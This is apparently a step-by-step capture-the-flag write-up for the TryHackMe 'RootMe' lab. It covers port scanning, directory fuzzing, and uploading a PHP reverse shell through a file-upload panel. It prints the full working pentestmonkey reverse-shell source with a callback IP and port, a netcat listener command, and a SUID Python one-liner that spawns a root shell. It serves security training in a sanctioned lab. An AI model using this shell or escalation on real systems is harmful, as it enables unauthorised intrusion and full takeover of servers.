# TryHackMe RootMe — Complete Walkthrough

## Overview

In this room, I enumerated the target, found its upload page, uploaded a PHP reverse shell, and used a SUID Python interpreter to become root. I verified both shell identities and located the two flags. Flag values are redacted below.

## 1. Scan the target

The target for this run was `10.144.186.164`. I started with an Nmap scan:

```bash
nmap -A 10.144.186.164
```

The scan showed two open ports:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
```

Port 22 was SSH. Port 80 was an Apache web server, so I opened the site in a browser and moved on to web enumeration.

![TryHackMe RootMe page showing “Can you root me?”](./images/rootme-root-prompt.png)

## 2. Find the web directories with FFUF

I fuzzed the web root for common paths:

```bash
ffuf -w /usr/share/wordlists/dirb/common.txt \
  -u http://10.144.186.164/FUZZ \
  -mc 200
```

The useful results were:

```text
http://10.144.186.164/panel   [Status: 200]
http://10.144.186.164/uploads [Status: 200]
```

I opened `/panel/` and found the file-upload form. The `/uploads/` page showed the directory where uploaded files could be accessed. Those two pages gave me the route to initial access: upload the shell through the panel, then request it from the uploads directory.

![The /panel/ page with its file picker and Upload button](./images/rootme-panel.png)

## 3. Prepare and upload the reverse shell

I used the `rev.phtml` PHP reverse-shell file included with my notes. The callback address and port in the file were:

```php
$ip = '192.168.192.10';
$port = 8001;
```

I started a Netcat listener on that same address and port before triggering the uploaded file:

```bash
nc -lvnp 8001
```

Then I selected `rev.phtml` in the form at `http://10.144.186.164/panel/` and clicked **Upload**. The file appeared under `/uploads/`. I opened:

```text
http://10.144.186.164/uploads/rev.phtml
```

That request ran the PHP file on the target and connected back to my listener. The shell started as the Apache web-service account, `www-data`.

![The uploaded rev.phtml file listed in /uploads/](./images/rootme-uploads.png)

### Reverse-shell source used

This is the `rev.phtml` file from my archive. I used the callback settings shown above.

```php
<?php
// php-reverse-shell - A Reverse Shell implementation in PHP
// Copyright (C) 2007 pentestmonkey@pentestmonkey.net
//
// This tool may be used for legal purposes only.  Users take full responsibility
// for any actions performed using this tool.  The author accepts no liability
// for damage caused by this tool.  If these terms are not acceptable to you, then
// do not use this tool.
//
// In all other respects the GPL version 2 applies:
//
// This program is free software; you can redistribute it and/or modify
// it under the terms of the GNU General Public License version 2 as
// published by the Free Software Foundation.
//
// This program is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU General Public License for more details.
//
// You should have received a copy of the GNU General Public License along
// with this program; if not, write to the Free Software Foundation, Inc.,
// 51 Franklin Street, Fifth Floor, Boston, MA 02110-1301 USA.
//
// This tool may be used for legal purposes only.  Users take full responsibility
// for any actions performed using this tool.  If these terms are not acceptable to
// you, then do not use this tool.
//
// You are encouraged to send comments, improvements or suggestions to
// me at pentestmonkey@pentestmonkey.net
//
// Description
// -----------
// This script will make an outbound TCP connection to a hardcoded IP and port.
// The recipient will be given a shell running as the current user (apache normally).
//
// Limitations
// -----------
// proc_open and stream_set_blocking require PHP version 4.3+, or 5+
// Use of stream_select() on file descriptors returned by proc_open() will fail and return FALSE under Windows.
// Some compile-time options are needed for daemonisation (like pcntl, posix).  These are rarely available.
//
// Usage
// -----
// See http://pentestmonkey.net/tools/php-reverse-shell if you get stuck.

set_time_limit (0);
$VERSION = "1.0";
$ip = '192.168.192.10';  // CHANGE THIS
$port = 8001;       // CHANGE THIS
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; /bin/sh -i';
$daemon = 0;
$debug = 0;

//
// Daemonise ourself if possible to avoid zombies later
//

// pcntl_fork is hardly ever available, but will allow us to daemonise
// our php process and avoid zombies.  Worth a try...
if (function_exists('pcntl_fork')) {
	// Fork and have the parent process exit
	$pid = pcntl_fork();
	
	if ($pid == -1) {
		printit("ERROR: Can't fork");
		exit(1);
	}
	
	if ($pid) {
		exit(0);  // Parent exits
	}

	// Make the current process a session leader
	// Will only succeed if we forked
	if (posix_setsid() == -1) {
		printit("Error: Can't setsid()");
		exit(1);
	}

	$daemon = 1;
} else {
	printit("WARNING: Failed to daemonise.  This is quite common and not fatal.");
}

// Change to a safe directory
chdir("/");

// Remove any umask we inherited
umask(0);

//
// Do the reverse shell...
//

// Open reverse connection
$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if (!$sock) {
	printit("$errstr ($errno)");
	exit(1);
}

// Spawn shell process
$descriptorspec = array(
   0 => array("pipe", "r"),  // stdin is a pipe that the child will read from
   1 => array("pipe", "w"),  // stdout is a pipe that the child will write to
   2 => array("pipe", "w")   // stderr is a pipe that the child will write to
);

$process = proc_open($shell, $descriptorspec, $pipes);

if (!is_resource($process)) {
	printit("ERROR: Can't spawn shell");
	exit(1);
}

// Set everything to non-blocking
// Reason: Occsionally reads will block, even though stream_select tells us they won't
stream_set_blocking($pipes[0], 0);
stream_set_blocking($pipes[1], 0);
stream_set_blocking($pipes[2], 0);
stream_set_blocking($sock, 0);

printit("Successfully opened reverse shell to $ip:$port");

while (1) {
	// Check for end of TCP connection
	if (feof($sock)) {
		printit("ERROR: Shell connection terminated");
		break;
	}

	// Check for end of STDOUT
	if (feof($pipes[1])) {
		printit("ERROR: Shell process terminated");
		break;
	}

	// Wait until a command is end down $sock, or some
	// command output is available on STDOUT or STDERR
	$read_a = array($sock, $pipes[1], $pipes[2]);
	$num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);

	// If we can read from the TCP socket, send
	// data to process's STDIN
	if (in_array($sock, $read_a)) {
		if ($debug) printit("SOCK READ");
		$input = fread($sock, $chunk_size);
		if ($debug) printit("SOCK: $input");
		fwrite($pipes[0], $input);
	}

	// If we can read from the process's STDOUT
	// send data down tcp connection
	if (in_array($pipes[1], $read_a)) {
		if ($debug) printit("STDOUT READ");
		$input = fread($pipes[1], $chunk_size);
		if ($debug) printit("STDOUT: $input");
		fwrite($sock, $input);
	}

	// If we can read from the process's STDERR
	// send data down tcp connection
	if (in_array($pipes[2], $read_a)) {
		if ($debug) printit("STDERR READ");
		$input = fread($pipes[2], $chunk_size);
		if ($debug) printit("STDERR: $input");
		fwrite($sock, $input);
	}
}

fclose($sock);
fclose($pipes[0]);
fclose($pipes[1]);
fclose($pipes[2]);
proc_close($process);

// Like print, but does nothing if we've daemonised ourself
// (I can't figure out how to redirect STDOUT like a proper daemon)
function printit ($string) {
	if (!$daemon) {
		print "$string\n";
	}
}

?>
```

## 4. Verify the initial shell and find the user flag

After the connection came back, I checked which account the shell was running as:

```bash
id
whoami
```

The shell identified the account as:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
```

`id` gives the numeric user and group IDs, while `whoami` prints the current username. This confirmed that I had a shell on the target as `www-data`, rather than root.

I searched the filesystem for the user flag:

```bash
find / -name user.txt 2>/dev/null
```

The search returned the location of `user.txt`. I read it with `cat`:

```bash
cat /var/www/user.txt
```

```text
THM{REDACTED}
```

`find /` searches from the filesystem root. `-name user.txt` matches the flag filename, and `2>/dev/null` hides permission-denied messages so the matching path is easy to see. I then used `cat` with the path returned by `find` to read the flag.

## 5. Find the SUID Python interpreter

Next, I searched for files with the SUID permission bit:

```bash
find / -perm -4000 -type f 2>/dev/null
```

Among the results was `/usr/bin/python2.7`. I checked its permissions and ownership:

```bash
ls -la /usr/bin/python2.7
```

The output was:

```text
-rwsr-xr-x 1 root root 3657904 Dec  9  2024 /usr/bin/python2.7
```

The `s` in `-rwsr-xr-x` means the SUID bit is set. The file is owned by `root`, so executing it gives Python an effective user ID of root. Since Python can run operating-system commands, this misconfiguration can be used to start a privileged shell.

The `find` options mean:

- `/` starts the search at the filesystem root.
- `-perm -4000` matches files with the SUID bit set.
- `-type f` restricts the results to regular files.
- `2>/dev/null` hides permission errors during the search.

## 6. Check the Python process IDs

Before launching the root shell, I checked Python’s real and effective user IDs:

```bash
/usr/bin/python2.7 -c 'import os; print "UID:", os.getuid(); print "EUID:", os.geteuid()'
```

The output was:

```text
UID: 33
EUID: 0
```

`UID: 33` is the real user ID of `www-data`, the account that owns the reverse shell. `EUID: 0` is the effective user ID Python received from the root-owned SUID executable. That difference showed that the SUID permission was working even though the original shell began as `www-data`.

## 7. Spawn and verify a root shell

I used Python to set the real UID to 0, then replace the Python process with Bash:

```bash
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.execl("/bin/bash", "bash")'
```

I verified the new identity:

```bash
whoami
```

```text
root
```

The `os.setuid(0)` call changes the real UID to root. `os.execl(...)` replaces Python with `/bin/bash`, so I got a Bash prompt running as root. I also checked the filesystem and located the root flag:

```bash
find / -name "*root.txt*" 2>/dev/null
```

The result was:

```text
/root/root.txt
```

## 8. Read the root flag

From the root shell, I read the flag:

```bash
cat /root/root.txt
```

```text
THM{REDACTED}
```

## Attack path recap

```text
Nmap: SSH on 22 and Apache on 80
  → FFUF: /panel and /uploads
  → upload rev.phtml through /panel
  → trigger it from /uploads and catch the connection with Netcat
  → verify www-data with id and whoami
  → find user.txt
  → find root-owned SUID /usr/bin/python2.7
  → use Python to become root
  → find and read /root/root.txt
```